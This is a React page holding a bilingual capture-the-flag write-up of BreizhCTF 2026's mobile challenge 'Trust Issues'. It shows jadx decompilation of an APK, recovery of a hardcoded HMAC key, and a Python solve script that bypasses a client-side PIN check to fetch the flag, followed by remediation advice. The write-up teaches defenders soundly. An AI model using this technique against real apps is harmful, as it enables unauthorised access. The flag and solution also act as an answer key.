import { Smartphone, Key, Shield, Zap, Heart, Lock, Binary } from "lucide-react";
import { RevealFlagBlock } from "@/components/RevealFlag";
import { PageHeader } from "@/components/PageHeader";

import { T } from "@/components/T";
function CodeBlock({
  children,
  title,
  result,
}: {
  children: string;
  title?: React.ReactNode;
  result?: boolean;
}) {
  const label = result ? <T fr="Résultat" en="Output" /> : title;
  return (
    <div className="my-4">
      {label && (
        <p className={`mb-1 text-xs font-mono ${result ? "text-primary" : "text-muted-foreground"}`}>
          {label}
        </p>
      )}
      <pre className="overflow-x-auto rounded-lg border border-border bg-card p-4 font-mono text-sm text-muted-foreground">
        <code className="whitespace-pre">{children}</code>
      </pre>
    </div>
  );
}

function InfoBox({ children }: { children: React.ReactNode }) {
  return (
    <div className="my-4 rounded-lg border border-primary/30 bg-primary/5 px-5 py-4 text-sm text-muted-foreground">
      {children}
    </div>
  );
}

export const metadata = {
  title: "Trust Issues - BreizhCTF 2026 | 0xbbuddha",
  description:
    "Writeup Trust Issues (BreizhCTF 2026, Mobile) : reverse APK Android avec jadx, extraction d'une clé HMAC hardcodée splitée en 4 tableaux, bypass de la vérification PIN côté client.",
};

export default function WriteupTrustIssuesPage() {
  return (
    <div className="mx-auto max-w-4xl px-4 py-8 sm:px-6 lg:px-10 lg:py-10">
      <PageHeader
        eyebrow="Writeup"
        title="Trust Issues - BreizhCTF 2026"
        description={<T fr="Une app Android pour gérer les flags du CTF. Credentials fournis : player / ctf2026. La clé HMAC pour signer les requêtes est hardcodée dans le binaire, splitée en 4 tableaux pour faire joli. Et la vérification PIN ? Uniquement côté client." en="An Android app to manage the CTF's flags. Credentials provided: player / ctf2026. The HMAC key that signs requests is hardcoded in the binary, split into 4 arrays for show. And the PIN check? Client side only." />}
        breadcrumbs={[
          { label: "README", href: "/" },
          { label: "Writeups", href: "/writeups" },
          { label: "Trust Issues" },
        ]}
        stats={[
          { label: "CTF", value: "BreizhCTF 2026" },
          { label: <T fr="Catégorie" en="Category" />, value: "Mobile" },
          { label: "Date", value: "2026-05-22" },
        ]}
      />

      <article className="mt-8 space-y-12">

        <section className="rounded-lg border border-primary/20 bg-primary/5 p-6">
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Heart className="size-5 text-primary" />
            Contexte
          </>} en={<><Heart className="size-5 text-primary" /> Context</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Un APK Android avec des credentials fournis. Mon premier réflexe : lancer{" "}
            <code className="rounded bg-muted px-1">jadx</code> et lire le code Java
            décompilé. La logique réseau est souvent la plus révélatrice dans ce type de challenge.
          </>} en={<>An Android APK with credentials provided. My first move: run{" "} <code className="rounded bg-muted px-1">jadx</code> and read the decompiled Java. The networking code is often the most telling part in this kind of challenge.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            En quelques minutes, j&apos;ai identifié trois fichiers intéressants :{" "}
            <code className="rounded bg-muted px-1">ApiConfig.java</code> pour l&apos;URL de base,{" "}
            <code className="rounded bg-muted px-1">ApiClient.java</code> pour la logique réseau,
            et <code className="rounded bg-muted px-1">PinManager.java</code> pour la gestion du PIN.
          </>} en={<>Within a few minutes I had found three interesting files:{" "} <code className="rounded bg-muted px-1">ApiConfig.java</code> for the base URL,{" "} <code className="rounded bg-muted px-1">ApiClient.java</code> for the networking logic, and <code className="rounded bg-muted px-1">PinManager.java</code> for the PIN handling.</>} /></p>
          <p className="text-muted-foreground"><T fr={<>
            Dans <code className="rounded bg-muted px-1">ApiClient.java</code>, j&apos;ai vu une
            clé HMAC découpée en quatre tableaux. Et dans{" "}
            <code className="rounded bg-muted px-1">PinManager.java</code>, un simple booléen
            en mémoire. La suite était évidente.
          </>} en={<>In <code className="rounded bg-muted px-1">ApiClient.java</code>, I saw an HMAC key cut into four arrays. And in{" "} <code className="rounded bg-muted px-1">PinManager.java</code>, a plain boolean in memory. The rest was obvious.</>} /></p>
        </section>

        <section className="rounded-lg border border-primary/20 bg-primary/5 p-6">
          <div className="flex items-center gap-2 mb-2">
            <Zap className="size-5 text-primary" />
            <span className="font-mono text-sm font-semibold text-primary">Flag</span>
          </div>
          <RevealFlagBlock title="Flag">
{`BZHCTF{4i_&_cl13nt_s1d3_ch3cks_4r3_n0t_s3cur1ty}`}
          </RevealFlagBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Smartphone className="size-5 text-primary" />
            1. Reconnaissance
          </>} en={<><Smartphone className="size-5 text-primary" /> 1. Reconnaissance</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Première étape : identifier le fichier et décompiler.
          </>} en={<>First step: identify the file and decompile it.</>} /></p>
          <CodeBlock title={<T fr="Identification et décompilation" en="Identification and decompilation" />}>
{`$ file trust-issues.apk
trust-issues.apk: Zip archive data

$ jadx -d trust_jadx/ trust-issues.apk`}
          </CodeBlock>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le package principal est <code className="rounded bg-muted px-1">com.breizhctf.trustissues</code>.
            La structure qui m&apos;intéresse :
          </>} en={<>The main package is <code className="rounded bg-muted px-1">com.breizhctf.trustissues</code>. The part I care about:</>} /></p>
          <CodeBlock title="Fichiers pertinents">
{`api/ApiConfig.java   -> URL de base
api/ApiClient.java   -> logique réseau (login, pin, flag)
api/PinManager.java  -> état de la vérification PIN`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Key className="size-5 text-primary" />
            2. Analyse statique
          </>} en={<><Key className="size-5 text-primary" /> 2. Static analysis</>} /></h2>

          <h3 className="mb-2 font-mono font-semibold text-foreground"><T fr={<>La clé HMAC hardcodée</>} en={<>The hardcoded HMAC key</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Dans <code className="rounded bg-muted px-1">ApiClient.java</code>, la clé est
            découpée en quatre tableaux de 8 octets. C&apos;est une tentative d&apos;obscurcissement
            pour qu&apos;elle ne ressorte pas directement dans une recherche de strings :
          </>} en={<>In <code className="rounded bg-muted px-1">ApiClient.java</code>, the key is cut into four 8-byte arrays. It&apos;s an attempt at obfuscation so it doesn&apos;t show up directly in a strings search:</>} /></p>
          <CodeBlock title={<T fr="ApiClient.java - clé HMAC" en="ApiClient.java: HMAC key" />}>
{`private static final byte[] _k0 = {-115, -34, 107, -68, 44, 91, 35, 42};
private static final byte[] _k1 = {-26, -49, -76, -15, 18, 120, -85, 100};
private static final byte[] _k2 = {-29, 33, -3, 54, 111, -1, 55, -85};
private static final byte[] _k3 = {-56, 119, -78, -44, -116, 110, -34, 29};

private final byte[] getVerifyKey() {
    return ArraysKt.plus(ArraysKt.plus(ArraysKt.plus(_k0, _k1), _k2), _k3);
}`}
          </CodeBlock>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Java utilise des bytes signés, Python des bytes non signés. Je reconstitue la clé
            en appliquant <code className="rounded bg-muted px-1">b & 0xFF</code> sur chaque valeur.
          </>} en={<>Java uses signed bytes, Python unsigned bytes. I rebuild the key by applying <code className="rounded bg-muted px-1">b & 0xFF</code> to each value.</>} /></p>

          <h3 className="mb-2 mt-6 font-mono font-semibold text-foreground"><T fr={<>
            Le header X-Verify-Token
          </>} en={<>The X-Verify-Token header</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            La requête vers <code className="rounded bg-muted px-1">/admin/flag</code> exige
            un header signé :
          </>} en={<>The request to <code className="rounded bg-muted px-1">/admin/flag</code> requires a signed header:</>} /></p>
          <CodeBlock title={<T fr="ApiClient.java - construction du token" en="ApiClient.java: building the token" />}>
{`private final String computeVerifyToken(String token, String endpoint) {
    Mac mac = Mac.getInstance("HmacSHA256");
    mac.init(new SecretKeySpec(getVerifyKey(), "HmacSHA256"));
    String data = token + ":" + endpoint;
    return mac.doFinal(data.getBytes(UTF_8));  // encodé en hex
}

// Requête finale :
Request request = new Request.Builder()
    .url(BASE_URL + "/admin/flag")
    .header("Authorization", "Bearer " + token)
    .header("X-Verify-Token", verifyToken)
    .build();`}
          </CodeBlock>

          <h3 className="mb-2 mt-6 font-mono font-semibold text-foreground"><T fr={<>
            La vérification PIN côté client uniquement
          </>} en={<>The PIN check, client side only</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Avant d&apos;appeler <code className="rounded bg-muted px-1">/admin/flag</code>,
            l&apos;app vérifie un PIN. Mais cette vérification est purement en mémoire :
          </>} en={<>Before calling <code className="rounded bg-muted px-1">/admin/flag</code>, the app checks a PIN. But that check lives only in memory:</>} /></p>
          <CodeBlock title="ApiClient.java - garde-fou PIN">
{`if (!PinManager.INSTANCE.isVerified()) {
    return "PIN verification required";
}`}
          </CodeBlock>
          <InfoBox><T fr={<>
            Le serveur ne sait pas si le PIN a été vérifié. Ce garde-fou n&apos;existe que dans
            l&apos;app. Si j&apos;appelle directement l&apos;API avec le bon token et le bon
            X-Verify-Token, le serveur répond normalement - sans aucune mention du PIN.
          </>} en={<>The server has no idea whether the PIN was checked. This safeguard only exists in the app. If I call the API directly with the right token and the right X-Verify-Token, the server answers normally, with no mention of the PIN.</>} /></InfoBox>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Lock className="size-5 text-primary" />
            3. Exploitation
          </>} en={<><Lock className="size-5 text-primary" /> 3. Exploitation</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le chemin est direct : login pour obtenir un JWT, calcul du{" "}
            <code className="rounded bg-muted px-1">X-Verify-Token</code>, appel direct à{" "}
            <code className="rounded bg-muted px-1">/admin/flag</code> sans passer par l&apos;app.
          </>} en={<>The path is direct: log in to get a JWT, compute the{" "} <code className="rounded bg-muted px-1">X-Verify-Token</code>, call{" "} <code className="rounded bg-muted px-1">/admin/flag</code> directly without going through the app.</>} /></p>
          <CodeBlock title="solve.py">
{`import hmac, hashlib, json, urllib.request

# Reconstruction de la clé (bytes Java signés -> Python non signés)
def jbyte(b): return b & 0xFF

k0 = bytes([jbyte(x) for x in [-115, -34, 107, -68, 44, 91, 35, 42]])
k1 = bytes([jbyte(x) for x in [-26, -49, -76, -15, 18, 120, -85, 100]])
k2 = bytes([jbyte(x) for x in [-29, 33, -3, 54, 111, -1, 55, -85]])
k3 = bytes([jbyte(x) for x in [-56, 119, -78, -44, -116, 110, -34, 29]])
key = k0 + k1 + k2 + k3

BASE = "https://i-have-trust-issues.ctf.bzh"

# 1. Login avec les credentials fournis
login_data = json.dumps({"username": "player", "password": "ctf2026"}).encode()
req = urllib.request.Request(
    BASE + "/login",
    data=login_data,
    headers={"Content-Type": "application/json"},
    method="POST",
)
with urllib.request.urlopen(req) as r:
    token = json.loads(r.read())["token"]

# 2. Calcul du X-Verify-Token
verify_token = hmac.new(
    key,
    (token + ":/admin/flag").encode(),
    hashlib.sha256,
).hexdigest()

# 3. Appel direct sans passer par la vérification PIN
req2 = urllib.request.Request(
    BASE + "/admin/flag",
    headers={
        "Authorization": f"Bearer {token}",
        "X-Verify-Token": verify_token,
    },
)
with urllib.request.urlopen(req2) as r:
    print(json.loads(r.read())["flag"])`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`BZHCTF{4i_&_cl13nt_s1d3_ch3cks_4r3_n0t_s3cur1ty}`}
          </CodeBlock>
        </section>

        <section className="rounded-lg border border-border bg-card p-6">
          <h2 className="mb-3 font-mono font-semibold text-primary"><T fr={<>
            <Binary className="size-4 text-primary inline mr-2" />
            Ce que j&apos;en retiens
          </>} en={<><Binary className="size-4 text-primary inline mr-2" /> What I take away from it</>} /></h2>
          <ul className="space-y-2 text-sm text-muted-foreground">
            <li><T fr={<>
              <strong>Une clé secrète dans un binaire distribué n&apos;est pas un secret.</strong>{" "}
              Peu importe qu&apos;elle soit splitée en 4 tableaux ou obfusquée d&apos;une autre
              façon - jadx la décompile et je la reconstitue en 3 lignes Python.
            </>} en={<><strong>A secret key in a distributed binary is not a secret.</strong>{" "} It doesn&apos;t matter whether it&apos;s split into 4 arrays or obfuscated some other way: jadx decompiles it and I rebuild it in 3 lines of Python.</>} /></li>
            <li><T fr={<>
              <strong>Les checks côté client ne protègent pas le serveur.</strong> La vérification
              PIN ne sert qu&apos;à l&apos;UX - le serveur n&apos;a aucun moyen de savoir si
              elle a été faite ou non. N&apos;importe quelle requête directe avec les bons headers
              passe.
            </>} en={<><strong>Client-side checks don&apos;t protect the server.</strong> The PIN check is only there for the UX: the server has no way of knowing whether it happened. Any direct request with the right headers goes through.</>} /></li>
            <li><T fr={<>
              <strong>jadx est très efficace</strong> sur les APKs non obfusqués. En moins de
              5 minutes j&apos;avais toute la logique d&apos;auth sous les yeux, bien plus lisible
              que du bytecode brut.
            </>} en={<><strong>jadx is very effective</strong> on non-obfuscated APKs. In under 5 minutes I had the whole auth logic in front of me, far more readable than raw bytecode.</>} /></li>
          </ul>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Shield className="size-5 text-primary" />
            Comment le corriger
          </>} en={<><Shield className="size-5 text-primary" /> How to fix it</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Deux corrections indépendantes, chacune suffisante pour fermer une des deux failles :
          </>} en={<>Two independent fixes, each one enough to close one of the two holes:</>} /></p>
          <ul className="list-disc list-inside space-y-2 text-sm text-muted-foreground">
            <li><T fr={<>
              <strong>Pour le PIN</strong> : le lier à la session côté serveur. À la vérification
              PIN réussie, le serveur émet un token de session supplémentaire. Sans ce token,
              l&apos;accès à <code className="rounded bg-muted px-1">/admin/flag</code> est refusé.
            </>} en={<><strong>For the PIN</strong>: tie it to the session on the server. When the PIN check succeeds, the server issues an extra session token. Without that token, access to <code className="rounded bg-muted px-1">/admin/flag</code> is refused.</>} /></li>
            <li><T fr={<>
              <strong>Pour la clé HMAC</strong> : ne jamais embarquer un secret cryptographique
              dans un binaire distribué. La clé doit être dérivée d&apos;un secret serveur,
              échangée dynamiquement (OAuth PKCE, JWT signé côté serveur, etc.).
            </>} en={<><strong>For the HMAC key</strong>: never ship a cryptographic secret in a distributed binary. The key should be derived from a server secret or exchanged dynamically (OAuth PKCE, a JWT signed on the server, etc.).</>} /></li>
          </ul>
        </section>

      </article>
    </div>
  );
}
